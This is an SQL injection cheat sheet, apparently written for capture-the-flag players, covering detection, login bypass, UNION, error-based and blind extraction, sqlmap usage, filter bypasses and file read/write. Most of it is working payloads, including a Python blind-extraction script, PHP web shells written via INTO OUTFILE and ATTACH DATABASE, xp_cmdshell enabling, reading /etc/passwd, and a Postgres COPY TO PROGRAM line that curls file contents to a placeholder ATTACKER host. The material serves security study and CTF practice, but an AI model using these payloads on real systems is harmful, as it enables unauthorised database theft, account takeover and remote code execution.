---
title: SQL injection (manual, blind, sqlmap, DB specifics, filter bypass)
category: web
tags: [sqli, sql injection, union, blind, boolean, time-based, error-based, sqlmap, sqlite, mysql, mariadb, postgres, postgresql, mssql, login bypass, ffifdyop, waf bypass, tamper, information_schema, sqlite_master, group_concat, second order]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection, https://portswigger.net/web-security/sql-injection/cheat-sheet, https://github.com/sqlmapproject/sqlmap/wiki/Usage, https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html, https://github.com/zernanvash/cheatsheet, https://cvk.posthaven.com/sql-injection-with-raw-md5-hashes]
---
# SQL injection (manual, blind, sqlmap, DB specifics, filter bypass)

## Detecting SQLi and identifying the DBMS
**When you see:** Login form, search box, `?id=1`, sort/order parameter, errors like `You have an error in your SQL syntax` (MySQL), `SQLITE_ERROR` / `unrecognized token` / `near "x": syntax error` (SQLite), `unterminated quoted string` / `pg_query()` (Postgres), `Unclosed quotation mark` (MSSQL), `ORA-01756` (Oracle).
**Try:** Break the query, then fix it; compare true/false responses; then fingerprint.
```text
'      "      `      ')      ")      \          -> error or different page?
1' AND '1'='1      vs   1' AND '1'='2           -> boolean difference
1 AND 1=1          vs   1 AND 1=2               -> numeric context
1'||'              (concat works: Oracle/Postgres/SQLite)   1' '  (MySQL space concat)
' OR SLEEP(5)-- -  |  ';SELECT pg_sleep(5)--  |  '; WAITFOR DELAY '0:0:5'--
Fingerprint: sqlite_version() | @@version / version() (MySQL, MSSQL) | version() (Postgres) | banner FROM v$version (Oracle)
Comments: MySQL "-- -" or "#" ; SQLite/Postgres/MSSQL "--" ; inline /* */
```
**Pitfalls:** MySQL `--` needs a trailing space (`-- -` or `--+` in URLs). `#` in a URL must be `%23`. Python Flask CTFs almost always use SQLite; PHP usually MySQL; Node can be either.
**Sources:** https://portswigger.net/web-security/sql-injection/cheat-sheet

## Login / authentication bypass
**When you see:** Username/password form, query like `SELECT * FROM users WHERE username='$u' AND password='$p'`.
**Try:**
```text
admin'-- -          admin'#         admin'/*        admin' or '1'='1
' or 1=1-- -        ' or 1=1 limit 1-- -            ') or ('1'='1      ")) or 1=1-- -
username: admin   password: ' or ''='
' UNION SELECT 1,'admin','<known_md5_of_x>'-- -        (when password is hashed and compared in code)
' or 1=1 LIMIT 1 OFFSET 1-- -                           (pick a different row)
```
**Pitfalls:** If the app checks that the returned username equals the input, use `admin'-- -` rather than `' or 1=1`. If it checks row count == 1, add `LIMIT 1`. Some filters block `or` - in MySQL use `||` (in SQLite/Postgres `||` is string concat, not OR), case variants `oR`, or the MySQL type-coercion trick `'='` / `'=0-- -` (string compared to 0 is true for non-numeric strings).
**Sources:** https://github.com/zernanvash/cheatsheet (guides/Web Exploitation Playbook.md)

## md5($pass, true) raw-hash bypass (ffifdyop)
**When you see:** PHP source `"SELECT * FROM admin WHERE pass = '".md5($password,true)."'"`.
**Try:** Use input whose raw MD5 bytes contain `'or'<digit>` so the query becomes always true.
```text
password = ffifdyop        -> md5 raw = 'or'6\xc9]\x99... -> WHERE pass=''or'6...'  (true)
password = 129581926211651571912466741651878684928   (another md5 raw: ...'or'1... ; for sha1($p,true) search for similar inputs)
```
**Pitfalls:** Only works with raw (binary) output, not hex. 
**Sources:** https://cvk.posthaven.com/sql-injection-with-raw-md5-hashes

## UNION-based extraction (MySQL / SQLite / Postgres)
**When you see:** Query results are printed on the page.
**Try:** Find column count, find which columns are reflected, then dump schema and data.
```sql
' ORDER BY 1-- -   ' ORDER BY 2-- - ...      -- until error; or: ' UNION SELECT NULL,NULL,NULL-- -
' UNION SELECT 1,2,3-- -                     -- which numbers appear on page?
-1' UNION SELECT 1,2,3-- -                   -- make original query return nothing so your row shows
-- MySQL
' UNION SELECT 1,group_concat(schema_name),3 FROM information_schema.schemata-- -
' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT 1,group_concat(column_name),3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,group_concat(username,0x3a,password SEPARATOR 0x0a),3 FROM users-- -
-- SQLite
' UNION SELECT 1,group_concat(sql),3 FROM sqlite_master-- -          -- full CREATE statements = tables+columns
' UNION SELECT 1,group_concat(name),3 FROM pragma_table_info('flags')-- -
' UNION SELECT 1,group_concat(flag),3 FROM flags-- -
-- Postgres
' UNION SELECT NULL,string_agg(table_name,','),NULL FROM information_schema.tables WHERE table_schema='public'--
' UNION SELECT NULL,string_agg(column_name,','),NULL FROM information_schema.columns WHERE table_name='users'--
-- MSSQL
' UNION SELECT NULL,STRING_AGG(name,','),NULL FROM sys.tables--      (or FOR XML PATH(''))
```
**Pitfalls:** Types must match in Postgres/MSSQL - use `NULL` or cast (`::text`). MySQL `group_concat` truncates at 1024 chars: use `LIMIT x,1`, `substring()`, or `json_arrayagg()`. Flags often in a table named `flag`, `flags`, `secret`, or in a hidden column of `users`.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/MySQL%20Injection.md, https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/SQLite%20Injection.md

## Error-based extraction
**When you see:** Verbose DB errors printed but no query output.
**Try:**
```sql
-- MySQL (max ~32 chars per error; use substring)
' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))-- -
' AND updatexml(1,concat(0x7e,(SELECT substring(group_concat(flag),1,30) FROM flags),0x7e),1)-- -
-- Postgres
' AND 1=CAST((SELECT string_agg(flag,',') FROM flags) AS int)--
-- MSSQL
' AND 1=CONVERT(int,(SELECT TOP 1 flag FROM flags))--
-- SQLite (boolean via error)
' AND CASE WHEN (substr((SELECT flag FROM flags),1,1)='f') THEN 1 ELSE load_extension(1) END-- -
```
**Pitfalls:** extractvalue/updatexml output is truncated at 32 chars: loop with `substring(x,31,30)` etc.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection

## Boolean / time-based blind with a Python script
**When you see:** Only "Welcome"/"Invalid" or same page regardless; or no difference at all (then time-based).
**Try:** Write a binary-search extractor; it is faster and more controllable than sqlmap on custom oracles.
```python
import requests, string
URL = "http://target/login"
def ok(cond):
    r = requests.post(URL, data={"username": f"admin' AND ({cond})-- -", "password": "x"})
    return "Welcome" in r.text                      # adjust oracle; for time: r.elapsed.total_seconds() > 2
def extract(q, maxlen=100):
    out = ""
    for i in range(1, maxlen+1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo+hi)//2
            if ok(f"unicode(substr(({q}),{i},1))>{mid}"): lo = mid+1     # MySQL: ascii(substring(...)); Postgres: ascii(substr(...))
            else: hi = mid
        if lo == 32: break
        out += chr(lo); print(out)
    return out
extract("SELECT group_concat(sql) FROM sqlite_master")
extract("SELECT flag FROM flags LIMIT 1")
```
```sql
-- time-based conditions
MySQL:    ' AND IF(ascii(substring((SELECT flag FROM flags),1,1))>100,SLEEP(2),0)-- -
Postgres: ';SELECT CASE WHEN (ascii(substr((SELECT flag FROM flags),1,1))>100) THEN pg_sleep(2) ELSE pg_sleep(0) END--
SQLite:   ' AND 1=CASE WHEN (unicode(substr((SELECT flag FROM flags),1,1))>100) THEN randomblob(300000000) ELSE 1 END-- -
MSSQL:    '; IF (ascii(substring((SELECT TOP 1 flag FROM flags),1,1))>100) WAITFOR DELAY '0:0:2'--
-- LIKE-based (when substr/ascii blocked): flag LIKE 'CTF{a%'  (escape _ and %; use GLOB in SQLite for case-sensitivity)
```
**Pitfalls:** MySQL string compare is case-insensitive by default - use `ascii()`/`BINARY`/hex. Keep request concurrency low on time-based. Use `requests.Session()` for cookies.
**Sources:** https://portswigger.net/web-security/sql-injection/blind

## sqlmap essentials
**When you see:** Confirmed or suspected injection and the challenge allows automated tools.
**Try:** Save the raw request from Burp (`req.txt`) and point sqlmap at it; mark injection point with `*`.
```bash
sqlmap -u "http://target/item.php?id=1" --batch --dbs
sqlmap -r req.txt --batch -p username --level 5 --risk 3
sqlmap -r req.txt --batch --dbms=sqlite --technique=BT -T flags --dump
sqlmap -u "http://target/api" --data '{"id":"1*"}' --batch            # JSON body, * = injection point
sqlmap -u "http://target/" --cookie "id=1*" --level 2 --batch            # cookie injection
sqlmap -u "http://target/?id=1" -D app -T users -C username,password --dump
sqlmap -u "http://target/?id=1" --sql-query "SELECT flag FROM flags"
sqlmap -u "http://target/?id=1" --file-read=/etc/passwd                  # MySQL FILE priv / Postgres
sqlmap -u "http://target/?id=1" --os-shell                               # stacked/outfile capable
sqlmap -u "http://target/?id=1" --tamper=space2comment,between,randomcase --random-agent
sqlmap -u "http://target/?id=1" --flush-session --fresh-queries          # re-test after changes
sqlmap -u "http://target/search" --data "q=a" --string "found" --batch   # define the true-page marker
sqlmap -r req.txt --second-url "http://target/profile" --batch          # second-order injection
```
**Pitfalls:** sqlmap misses custom oracles, CSRF tokens (use `--csrf-token=name`), and websockets (needs a proxy). Respect CTF rules - some forbid sqlmap on shared infra; it is noisy. Useful tampers: `space2comment`, `space2plus`, `between`, `charencode`, `charunicodeescape`, `equaltolike`, `randomcase`, `versionedkeywords`, `apostrophemask`.
**Sources:** https://github.com/sqlmapproject/sqlmap/wiki/Usage

## Filter / WAF bypasses
**When you see:** Responses like "Hacker detected", keywords stripped (`SELECT` -> ``), spaces blocked, quotes escaped.
**Try:**
```text
Spaces:     /**/  %09 %0a %0c %0d %a0  ()  +      e.g. '/**/UNION/**/SELECT/**/1,2-- -    '||(select(flag)from(flags))||'
Keywords:   SeLeCt  UNIunionON (if stripped once)  /*!50000UNION*/ /*!SELECT*/ (MySQL versioned comments)
Quotes:     0x61646d696e (hex 'admin')  CHAR(97,100,109,105,110)  $$admin$$ (Postgres)  char(97)||char(100) (SQLite)
Commas:     substr(x FROM 1 FOR 1)   UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c   LIMIT 1 OFFSET 0
=, <, >:    LIKE, GLOB, BETWEEN 97 AND 97, IN (97), REGEXP, instr()
OR / AND:   || / &&  (MySQL)   ;  or put logic in CASE WHEN
information_schema blocked (MySQL): mysql.innodb_table_stats, sys.schema_table_statistics, sys.x$schema_flattened_keys
Backslash escaping \' : use a trailing \ in one field to escape the next quote: user=\ & pass= OR 1=1-- -
Multibyte (GBK) addslashes bypass: %bf%27 or %df%27
Unicode/fullwidth normalization: ＇ (U+FF07) may normalize to ' after filtering
```
**Pitfalls:** Check whether the filter runs before or after URL-decoding (double encode `%2527`). Test each banned token separately to map the blacklist.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/sql-injection/index.html, https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/README.md

## Injection in ORDER BY, LIMIT, INSERT, UPDATE and table names
**When you see:** `?sort=name`, `?order=asc`, `?column=`, registration/profile update forms, CSV export with column choice.
**Try:**
```sql
-- ORDER BY (cannot use UNION directly; use boolean/time via CASE)
?sort=(CASE WHEN (SELECT substr(flag,1,1) FROM flags)='C' THEN name ELSE price END)
?sort=IF((SELECT 1)=1,name,price)                        -- MySQL
?sort=1,(SELECT 1 FROM (SELECT SLEEP(2))x)               -- time
-- INSERT (registration): close the values and add your own row / subquery
username=x', (SELECT flag FROM flags))-- -
username=x' || (SELECT flag FROM flags) || '              -- SQLite/Postgres concat into a visible field
-- UPDATE profile: set your own role
bio=x', role='admin' WHERE username='me'-- -
```
**Pitfalls:** Check the column order of the INSERT from source. In SQLite `||` concatenates; in MySQL it is OR unless PIPES_AS_CONCAT.
**Sources:** https://portswigger.net/web-security/sql-injection

## File read/write and RCE from SQLi
**When you see:** MySQL with FILE privilege, Postgres superuser, SQLite with stacked queries, writable webroot.
**Try:**
```sql
MySQL:    ' UNION SELECT 1,LOAD_FILE('/var/www/html/config.php'),3-- -
          ' UNION SELECT 1,'<?php system($_GET[c]);?>',3 INTO OUTFILE '/var/www/html/s.php'-- -
          SHOW VARIABLES LIKE 'secure_file_priv'   (empty = allowed anywhere)
Postgres: '; COPY (SELECT '') TO PROGRAM 'curl http://ATTACKER/$(cat /flag|base64)'--
          SELECT pg_read_file('/etc/passwd',0,2000);   CREATE TABLE t(x text); COPY t FROM '/flag.txt'; SELECT * FROM t;
SQLite:   '; ATTACH DATABASE '/var/www/html/s.php' AS s; CREATE TABLE s.p(d text); INSERT INTO s.p VALUES('<?php system($_GET["c"]);?>');--
MSSQL:    '; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; EXEC xp_cmdshell 'whoami';--
```
**Pitfalls:** Stacked queries depend on the driver: PHP `mysqli_multi_query` and PDO (emulated prepares) allow them; plain `mysqli_query` does not; Python `sqlite3.execute` rejects multiple statements (`executescript` allows).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/SQL%20Injection/PostgreSQL%20Injection.md

## Second-order and blind out-of-band
**When you see:** Input stored safely (e.g. registered username) but later used in another query (password change, profile page, admin report).
**Try:** Register a username containing the payload, then trigger the second feature. For OOB, MySQL on Windows `LOAD_FILE('\\\\x.ATTACKER\\a')`, Postgres `COPY ... TO PROGRAM 'nslookup ...'`, MSSQL `xp_dirtree`.
```text
register: admin'-- -        then "change password" updates admin's password
register: ' UNION SELECT flag FROM flags-- -     then view profile/history page
```
**Pitfalls:** Usernames may be length-limited; keep payloads short (`'||(select flag from flags)||'`).
**Sources:** https://portswigger.net/web-security/sql-injection
